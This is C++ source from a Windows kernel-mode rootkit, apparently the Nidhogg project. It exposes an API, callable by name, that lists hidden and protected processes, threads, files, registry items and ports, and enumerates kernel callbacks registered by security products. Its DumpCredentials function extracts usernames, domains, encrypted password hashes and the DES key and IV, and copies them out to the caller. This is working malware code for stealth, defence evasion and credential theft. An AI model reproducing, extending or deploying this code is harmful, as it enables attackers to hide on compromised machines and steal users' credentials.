#include "pch.h"
#include "NofApiResults.h"
#include "IoctlShared.h"
#include "MemoryAllocator.hpp"
#include "NidhoggConfig.h"
#include "ProcessHandler.h"
#include "ThreadHandler.h"
#include "FileHandler.h"
#include "RegistryHandler.h"
#include "NetworkHandler.h"
#include "AntiAnalysisHandler.h"
#include "MemoryHandler.h"
#include "MemoryHelper.h"

constexpr SIZE_T NOF_MAX_LIST_ITEMS = 128;
constexpr SIZE_T NOF_MAX_RESULT_BYTES = 64 * 1024;

template<typename T>
bool NofValidRequest(const T* request) {
	return request && request->Header.Size == sizeof(T) &&
		request->Header.Version == NIDHOGG_NOF_API_VERSION &&
		KeGetCurrentIrql() == PASSIVE_LEVEL;
}

template<typename Native, typename Public, typename Fetch, typename Convert>
NTSTATUS NofFetchList(ULONG capacity, ULONG& required, Public* destination,
	Fetch fetch, Convert convert) {
	SIZE_T count = 0;
	NTSTATUS status = fetch(nullptr, count);
	if (!NT_SUCCESS(status)) return status;
	if (count > NOF_MAX_LIST_ITEMS) return STATUS_BUFFER_OVERFLOW;
	required = static_cast<ULONG>(count);
	if (count > capacity) return STATUS_BUFFER_TOO_SMALL;
	if (!count) return STATUS_SUCCESS;
	if (!destination) return STATUS_INVALID_PARAMETER;
	MemoryAllocator<Native*> native;
	MemoryAllocator<Public*> converted;
	if (!native.Alloc(count * sizeof(Native)) || !converted.Alloc(count * sizeof(Public)))
		return STATUS_INSUFFICIENT_RESOURCES;
	SIZE_T actual = count;
	status = fetch(native.Get(), actual);
	if (!NT_SUCCESS(status)) return status;
	if (actual != count) return STATUS_RETRY;
	for (SIZE_T index = 0; index < count; ++index) {
		if (!convert(native.Get()[index], converted.Get()[index]))
			return STATUS_DATA_ERROR;
	}
	return CopyKernelBuffer(destination, capacity * sizeof(Public), converted.Get(),
		count * sizeof(Public));
}

extern "C" NTSTATUS nidhogg$ListProcesses(NofApiIdList* request) {
	if (!NofValidRequest(request) || request->Type > static_cast<ULONG>(ProcessType::Hidden) ||
		(request->Capacity && !request->Items)) return STATUS_INVALID_PARAMETER;
	if (request->Type == static_cast<ULONG>(ProcessType::Protected) && !Features.ProcessProtection)
		return STATUS_NOT_SUPPORTED;
	if (!NidhoggProcessHandler) return STATUS_DEVICE_NOT_READY;
	return NofFetchList<ULONG, ULONG>(request->Capacity, request->Required, request->Items,
		[&](ULONG* items, SIZE_T& count) -> NTSTATUS {
			IoctlProcessList list{};
			list.Type = static_cast<ProcessType>(request->Type);
			list.Processes = items;
			list.Count = count;
			bool success = list.Type == ProcessType::Protected ?
				NidhoggProcessHandler->ListProtectedProcesses(&list, KernelMode) :
				NidhoggProcessHandler->ListHiddenProcesses(&list, KernelMode);
			count = list.Count;
			return success ? STATUS_SUCCESS : STATUS_UNSUCCESSFUL;
		}, [](ULONG source, ULONG& target) { target = source; return true; });
}

extern "C" NTSTATUS nidhogg$ListThreads(NofApiIdList* request) {
	if (!NofValidRequest(request) || request->Type > static_cast<ULONG>(ThreadType::Hidden) ||
		(request->Capacity && !request->Items)) return STATUS_INVALID_PARAMETER;
	if (request->Type == static_cast<ULONG>(ThreadType::Protected) && !Features.ThreadProtection)
		return STATUS_NOT_SUPPORTED;
	if (!NidhoggThreadHandler) return STATUS_DEVICE_NOT_READY;
	return NofFetchList<ULONG, ULONG>(request->Capacity, request->Required, request->Items,
		[&](ULONG* items, SIZE_T& count) -> NTSTATUS {
			IoctlThreadList list{};
			list.Type = static_cast<ThreadType>(request->Type);
			list.Threads = items;
			list.Count = count;
			bool success = list.Type == ThreadType::Protected ?
				NidhoggThreadHandler->ListProtectedThreads(&list, KernelMode) :
				NidhoggThreadHandler->ListHiddenThreads(&list, KernelMode);
			count = list.Count;
			return success ? STATUS_SUCCESS : STATUS_UNSUCCESSFUL;
		}, [](ULONG source, ULONG& target) { target = source; return true; });
}

extern "C" NTSTATUS nidhogg$ListRegitems(NofApiRegistryList* request) {
	if (!NofValidRequest(request) || request->Type > static_cast<ULONG>(RegItemType::HiddenValue) ||
		(request->Capacity && !request->Items)) return STATUS_INVALID_PARAMETER;
	if (!Features.RegistryFeatures || !NidhoggRegistryHandler) return STATUS_NOT_SUPPORTED;
	return NofFetchList<IoctlRegItem, NofApiRegistryEntry>(request->Capacity,
		request->Required, request->Items,
		[&](IoctlRegItem* items, SIZE_T& count) -> NTSTATUS {
			IoctlRegistryList list{};
			list.Type = static_cast<RegItemType>(request->Type);
			list.Items = items;
			list.Count = count;
			bool success = NidhoggRegistryHandler->ListRegistryItems(&list, KernelMode);
			count = list.Count;
			return success ? STATUS_SUCCESS : STATUS_UNSUCCESSFUL;
		}, [](const IoctlRegItem& source, NofApiRegistryEntry& target) {
			target.Type = static_cast<ULONG>(source.Type);
			if (!NT_SUCCESS(CopyKernelBuffer(target.KeyPath, sizeof(target.KeyPath),
				source.KeyPath, sizeof(source.KeyPath))) ||
				!NT_SUCCESS(CopyKernelBuffer(target.ValueName, sizeof(target.ValueName),
					source.ValueName, sizeof(source.ValueName))))
				return false;
			return wcsnlen_s(target.KeyPath, RTL_NUMBER_OF(target.KeyPath)) < RTL_NUMBER_OF(target.KeyPath) &&
				wcsnlen_s(target.ValueName, RTL_NUMBER_OF(target.ValueName)) < RTL_NUMBER_OF(target.ValueName);
		});
}

extern "C" NTSTATUS nidhogg$ListHiddenPorts(NofApiPortList* request) {
	if (!NofValidRequest(request) || request->Type > static_cast<ULONG>(PortType::UDP) ||
		(request->Capacity && !request->Items)) return STATUS_INVALID_PARAMETER;
	if (!NidhoggNetworkHandler) return STATUS_DEVICE_NOT_READY;
	return NofFetchList<IoctlHiddenPortEntry, NofApiPortEntry>(request->Capacity,
		request->Required, request->Items,
		[&](IoctlHiddenPortEntry* items, SIZE_T& count) -> NTSTATUS {
			IoctlHiddenPorts list{};
			list.Type = static_cast<PortType>(request->Type);
			list.Ports = items;
			list.Count = count;
			bool success = NidhoggNetworkHandler->ListHiddenPorts(&list, KernelMode);
			count = list.Count;
			return success ? STATUS_SUCCESS : STATUS_UNSUCCESSFUL;
		}, [](const IoctlHiddenPortEntry& source, NofApiPortEntry& target) {
			target.Port = source.Port;
			target.Remote = source.Remote ? 1 : 0;
			return true;
		});
}

extern "C" NTSTATUS nidhogg$ListFiles(NofApiFileList* request) {
	if (!NofValidRequest(request) || request->Type != static_cast<ULONG>(FileType::Protected) ||
		(request->Capacity && !request->Items)) return STATUS_INVALID_PARAMETER;
	if (!Features.FileProtection || !NidhoggFileHandler) return STATUS_NOT_SUPPORTED;
	IoctlFileList list{};
	list.Type = FileType::Protected;
	if (!NidhoggFileHandler->ListProtectedFiles(&list, KernelMode)) return STATUS_UNSUCCESSFUL;
	if (list.Count > NOF_MAX_LIST_ITEMS) return STATUS_BUFFER_OVERFLOW;
	request->Required = static_cast<ULONG>(list.Count);
	if (list.Count > request->Capacity) return STATUS_BUFFER_TOO_SMALL;
	if (!list.Count) return STATUS_SUCCESS;
	MemoryAllocator<PUCHAR> storage;
	MemoryAllocator<NofApiFileEntry*> converted;
	SIZE_T bytes = list.Count * (sizeof(WCHAR*) + 260 * sizeof(WCHAR));
	if (!storage.Alloc(bytes) || !converted.Alloc(list.Count * sizeof(NofApiFileEntry)))
		return STATUS_INSUFFICIENT_RESOURCES;
	list.Files = reinterpret_cast<WCHAR**>(storage.Get());
	PUCHAR text = storage.Get() + list.Count * sizeof(WCHAR*);
	for (SIZE_T index = 0; index < list.Count; ++index)
		list.Files[index] = reinterpret_cast<WCHAR*>(text + index * 260 * sizeof(WCHAR));
	SIZE_T count = list.Count;
	if (!NidhoggFileHandler->ListProtectedFiles(&list, KernelMode) || list.Count != count)
		return STATUS_RETRY;
	for (SIZE_T index = 0; index < count; ++index) {
		if (wcsnlen_s(list.Files[index], 260) >= 260) return STATUS_DATA_ERROR;
		NTSTATUS status = CopyKernelBuffer(converted.Get()[index].Path,
			sizeof(converted.Get()[index].Path), list.Files[index], sizeof(NofApiFileEntry));
		if (!NT_SUCCESS(status)) return status;
	}
	return CopyKernelBuffer(request->Items, request->Capacity * sizeof(NofApiFileEntry),
		converted.Get(), count * sizeof(NofApiFileEntry));
}

extern "C" NTSTATUS nidhogg$ListObcallbacks(NofApiObCallbackList* request) {
	if (!NofValidRequest(request) || request->Type > ObThreadType ||
		(request->Capacity && !request->Items)) return STATUS_INVALID_PARAMETER;
	if (!NidhoggAntiAnalysisHandler) return STATUS_DEVICE_NOT_READY;
	return NofFetchList<ObCallback, NofApiObCallbackEntry>(request->Capacity,
		request->Required, request->Items,
		[&](ObCallback* items, SIZE_T& count) -> NTSTATUS {
			IoctlCallbackList<ObCallback> list{};
			list.Type = static_cast<CallbackType>(request->Type);
			list.Callbacks = items;
			list.Count = count;
			NTSTATUS status = NidhoggAntiAnalysisHandler->ListObCallbacks(&list, KernelMode);
			count = list.Count;
			return status;
		}, [](const ObCallback& source, NofApiObCallbackEntry& target) {
			if (strnlen_s(source.DriverName, sizeof(source.DriverName)) >= sizeof(source.DriverName))
				return false;
			target.PreOperation = reinterpret_cast<ULONGLONG>(source.PreOperation);
			target.PostOperation = reinterpret_cast<ULONGLONG>(source.PostOperation);
			return NT_SUCCESS(CopyKernelBuffer(target.DriverName, sizeof(target.DriverName),
				source.DriverName, sizeof(source.DriverName)));
		});
}

extern "C" NTSTATUS nidhogg$ListPsroutines(NofApiPsRoutineList* request) {
	if (!NofValidRequest(request) || request->Type < PsCreateProcessTypeEx ||
		request->Type > PsImageLoadType || (request->Capacity && !request->Items))
		return STATUS_INVALID_PARAMETER;
	if (!NidhoggAntiAnalysisHandler) return STATUS_DEVICE_NOT_READY;
	return NofFetchList<PsRoutine, NofApiPsRoutineEntry>(request->Capacity,
		request->Required, request->Items,
		[&](PsRoutine* items, SIZE_T& count) -> NTSTATUS {
			IoctlCallbackList<PsRoutine> list{};
			list.Type = static_cast<CallbackType>(request->Type);
			list.Callbacks = items;
			list.Count = count;
			NTSTATUS status = NidhoggAntiAnalysisHandler->ListPsNotifyRoutines(&list, KernelMode);
			count = list.Count;
			return status;
		}, [](const PsRoutine& source, NofApiPsRoutineEntry& target) {
			if (strnlen_s(source.DriverName, sizeof(source.DriverName)) >= sizeof(source.DriverName))
				return false;
			target.CallbackAddress = source.CallbackAddress;
			return NT_SUCCESS(CopyKernelBuffer(target.DriverName, sizeof(target.DriverName),
				source.DriverName, sizeof(source.DriverName)));
		});
}

extern "C" NTSTATUS nidhogg$ListRegcallbacks(NofApiCmCallbackList* request) {
	if (!NofValidRequest(request) || (request->Capacity && !request->Items))
		return STATUS_INVALID_PARAMETER;
	if (!NidhoggAntiAnalysisHandler) return STATUS_DEVICE_NOT_READY;
	return NofFetchList<CmCallback, NofApiCmCallbackEntry>(request->Capacity,
		request->Required, request->Items,
		[&](CmCallback* items, SIZE_T& count) -> NTSTATUS {
			IoctlCallbackList<CmCallback> list{};
			list.Type = CmRegistryType;
			list.Callbacks = items;
			list.Count = count;
			NTSTATUS status = NidhoggAntiAnalysisHandler->ListRegistryCallbacks(&list, KernelMode);
			count = list.Count;
			return status;
		}, [](const CmCallback& source, NofApiCmCallbackEntry& target) {
			if (strnlen_s(source.DriverName, sizeof(source.DriverName)) >= sizeof(source.DriverName))
				return false;
			target.CallbackAddress = source.CallbackAddress;
			target.Context = source.Context;
			return NT_SUCCESS(CopyKernelBuffer(target.DriverName, sizeof(target.DriverName),
				source.DriverName, sizeof(source.DriverName)));
		});
}

extern "C" NTSTATUS nidhogg$ListDisabledCallbacks(NofApiDisabledCallbackList* request) {
	if (!NofValidRequest(request) || (request->Capacity && !request->Items))
		return STATUS_INVALID_PARAMETER;
	if (!NidhoggAntiAnalysisHandler) return STATUS_DEVICE_NOT_READY;
	constexpr SIZE_T bytes = FIELD_OFFSET(IoctlDisabledCallbackList, Callbacks) +
		NOF_MAX_LIST_ITEMS * sizeof(IoctlDisabledCallbackEntry);
	MemoryAllocator<IoctlDisabledCallbackList*> list;
	if (!list.Alloc(bytes)) return STATUS_INSUFFICIENT_RESOURCES;
	SIZE_T written = 0;
	NTSTATUS status = NidhoggAntiAnalysisHandler->ListDisabledCallbacks(list.Get(),
		NOF_MAX_LIST_ITEMS, &written);
	if (!NT_SUCCESS(status)) return status;
	if (list.Get()->Count > NOF_MAX_LIST_ITEMS || written > bytes) return STATUS_BUFFER_OVERFLOW;
	request->Required = static_cast<ULONG>(list.Get()->Count);
	if (list.Get()->Count > request->Capacity) return STATUS_BUFFER_TOO_SMALL;
	for (SIZE_T index = 0; index < list.Get()->Count; ++index) {
		request->Items[index].Type = static_cast<ULONG>(list.Get()->Callbacks[index].Type);
		request->Items[index].CallbackAddress = list.Get()->Callbacks[index].CallbackAddress;
	}
	return STATUS_SUCCESS;
}

NTSTATUS NofSafeCredentialCall(NTSTATUS(*operation)(void*), void* opaque) {
	__try {
		return operation(opaque);
	}
	__except (EXCEPTION_EXECUTE_HANDLER) {
		return GetExceptionCode();
	}
}

extern "C" NTSTATUS nidhogg$DumpCredentials(NofApiCredentialResult* request) {
	if (!NofValidRequest(request) || (request->Capacity && !request->Buffer))
		return STATUS_INVALID_PARAMETER;
	if (!NidhoggMemoryHandler) return STATUS_DEVICE_NOT_READY;
	IoctlCredentialsInfoSize info{};
	NTSTATUS status = NofSafeCredentialCall([](void* data) -> NTSTATUS {
		return NidhoggMemoryHandler->DumpCredentials(static_cast<IoctlCredentialsInfoSize*>(data));
	}, &info);
	if (!NT_SUCCESS(status)) return status;
	if (info.CredentialsCount == 0 || info.CredentialsCount > 32 ||
		info.DesKeySize == 0 || info.IvSize == 0 ||
		info.DesKeySize > NOF_MAX_RESULT_BYTES || info.IvSize > NOF_MAX_RESULT_BYTES)
		return STATUS_BUFFER_OVERFLOW;

	MemoryAllocator<IoctlCredentialsSize*> sizes;
	MemoryAllocator<IoctlCredentials*> entries;
	if (!sizes.Alloc(info.CredentialsCount * sizeof(IoctlCredentialsSize)) ||
		!entries.Alloc(info.CredentialsCount * sizeof(IoctlCredentials)))
		return STATUS_INSUFFICIENT_RESOURCES;
	struct SizeRequest { IoctlCredentialsSize* Items; SIZE_T Capacity; } sizeRequest{
		sizes.Get(), info.CredentialsCount
	};
	status = NofSafeCredentialCall([](void* data) -> NTSTATUS {
		auto input = static_cast<SizeRequest*>(data);
		return NidhoggMemoryHandler->GetCredentialsSize(input->Items, KernelMode, input->Capacity);
	}, &sizeRequest);
	if (!NT_SUCCESS(status)) return status;

	SIZE_T rawSize = info.DesKeySize + info.IvSize;
	SIZE_T headerSize = FIELD_OFFSET(NofApiCredentialBlob, Credentials) +
		info.CredentialsCount * sizeof(NofApiCredentialEntry);
	if (rawSize > NOF_MAX_RESULT_BYTES || headerSize > NOF_MAX_RESULT_BYTES - rawSize)
		return STATUS_BUFFER_OVERFLOW;
	for (SIZE_T index = 0; index < info.CredentialsCount; ++index) {
		const auto& item = sizes.Get()[index];
		SIZE_T itemSize = static_cast<SIZE_T>(item.UsernameAllocSize) +
			item.DomainAllocSize + item.EncryptedHashAllocSize;
		if (item.UsernameAllocSize > MAXUSHORT || item.DomainAllocSize > MAXUSHORT ||
			item.EncryptedHashAllocSize > MAXUSHORT ||
			itemSize > NOF_MAX_RESULT_BYTES - headerSize - rawSize)
			return STATUS_BUFFER_OVERFLOW;
		rawSize += itemSize;
	}
	SIZE_T required = headerSize + rawSize;
	request->Required = static_cast<ULONG>(required);
	if (required > request->Capacity) return STATUS_BUFFER_TOO_SMALL;

	MemoryAllocator<PUCHAR> raw;
	MemoryAllocator<PUCHAR> result;
	if (!raw.Alloc(rawSize) || !result.Alloc(required))
		return STATUS_INSUFFICIENT_RESOURCES;
	IoctlCredentialsInformation credentials{};
	credentials.Count = info.CredentialsCount;
	credentials.Creds = entries.Get();
	credentials.DesKey.Size = static_cast<ULONG>(info.DesKeySize);
	credentials.DesKey.Data = raw.Get();
	credentials.Iv.Size = static_cast<ULONG>(info.IvSize);
	credentials.Iv.Data = raw.Get() + info.DesKeySize;
	SIZE_T offset = info.DesKeySize + info.IvSize;
	for (SIZE_T index = 0; index < info.CredentialsCount; ++index) {
		const auto& size = sizes.Get()[index];
		credentials.Creds[index].Username.Buffer = reinterpret_cast<PWCH>(raw.Get() + offset);
		credentials.Creds[index].Username.MaximumLength = static_cast<USHORT>(size.UsernameAllocSize);
		offset += size.UsernameAllocSize;
		credentials.Creds[index].Domain.Buffer = reinterpret_cast<PWCH>(raw.Get() + offset);
		credentials.Creds[index].Domain.MaximumLength = static_cast<USHORT>(size.DomainAllocSize);
		offset += size.DomainAllocSize;
		credentials.Creds[index].EncryptedHash.Buffer = reinterpret_cast<PWCH>(raw.Get() + offset);
		credentials.Creds[index].EncryptedHash.MaximumLength = static_cast<USHORT>(size.EncryptedHashAllocSize);
		offset += size.EncryptedHashAllocSize;
	}
	status = NofSafeCredentialCall([](void* data) -> NTSTATUS {
		return NidhoggMemoryHandler->GetCredentials(
			static_cast<IoctlCredentialsInformation*>(data), KernelMode);
	}, &credentials);
	if (NT_SUCCESS(status)) {
		auto blob = reinterpret_cast<NofApiCredentialBlob*>(result.Get());
		blob->Version = NIDHOGG_NOF_API_VERSION;
		blob->Count = static_cast<ULONG>(info.CredentialsCount);
		blob->DesKeyOffset = static_cast<ULONG>(headerSize);
		blob->DesKeySize = credentials.DesKey.Size;
		blob->IvOffset = static_cast<ULONG>(headerSize + info.DesKeySize);
		blob->IvSize = credentials.Iv.Size;
		SIZE_T dataOffset = info.DesKeySize + info.IvSize;
		for (SIZE_T index = 0; index < info.CredentialsCount; ++index) {
			const auto& size = sizes.Get()[index];
			const auto& entry = credentials.Creds[index];
			if (entry.Username.Length > size.UsernameAllocSize ||
				entry.Domain.Length > size.DomainAllocSize ||
				entry.EncryptedHash.Length > size.EncryptedHashAllocSize) {
				status = STATUS_DATA_ERROR;
				break;
			}
			auto& target = blob->Credentials[index];
			target.UsernameOffset = static_cast<ULONG>(headerSize + dataOffset);
			target.UsernameSize = entry.Username.Length;
			dataOffset += size.UsernameAllocSize;
			target.DomainOffset = static_cast<ULONG>(headerSize + dataOffset);
			target.DomainSize = entry.Domain.Length;
			dataOffset += size.DomainAllocSize;
			target.EncryptedHashOffset = static_cast<ULONG>(headerSize + dataOffset);
			target.EncryptedHashSize = entry.EncryptedHash.Length;
			dataOffset += size.EncryptedHashAllocSize;
		}
		if (NT_SUCCESS(status)) {
			status = CopyKernelBuffer(result.Get() + headerSize, required - headerSize,
				raw.Get(), rawSize);
			if (NT_SUCCESS(status))
				status = CopyKernelBuffer(request->Buffer, request->Capacity,
					result.Get(), required);
		}
	}
	RtlSecureZeroMemory(raw.Get(), rawSize);
	RtlSecureZeroMemory(result.Get(), required);
	RtlSecureZeroMemory(entries.Get(), info.CredentialsCount * sizeof(IoctlCredentials));
	return status;
}

PVOID ResolveNidhoggNofResultImport(const CHAR* functionName) {
	struct Import { const CHAR* Name; PVOID Address; };
	static const Import imports[] = {
		{ "ListProcesses", reinterpret_cast<PVOID>(&nidhogg$ListProcesses) },
		{ "ListThreads", reinterpret_cast<PVOID>(&nidhogg$ListThreads) },
		{ "ListFiles", reinterpret_cast<PVOID>(&nidhogg$ListFiles) },
		{ "ListRegitems", reinterpret_cast<PVOID>(&nidhogg$ListRegitems) },
		{ "ListObcallbacks", reinterpret_cast<PVOID>(&nidhogg$ListObcallbacks) },
		{ "ListPsroutines", reinterpret_cast<PVOID>(&nidhogg$ListPsroutines) },
		{ "ListRegcallbacks", reinterpret_cast<PVOID>(&nidhogg$ListRegcallbacks) },
		{ "ListHiddenPorts", reinterpret_cast<PVOID>(&nidhogg$ListHiddenPorts) },
		{ "ListDisabledCallbacks", reinterpret_cast<PVOID>(&nidhogg$ListDisabledCallbacks) },
		{ "DumpCredentials", reinterpret_cast<PVOID>(&nidhogg$DumpCredentials) },
	};
	static_assert(RTL_NUMBER_OF(imports) == 10);
	for (const auto& entry : imports) {
		if (strcmp(functionName, entry.Name) == 0)
			return entry.Address;
	}
	return nullptr;
}
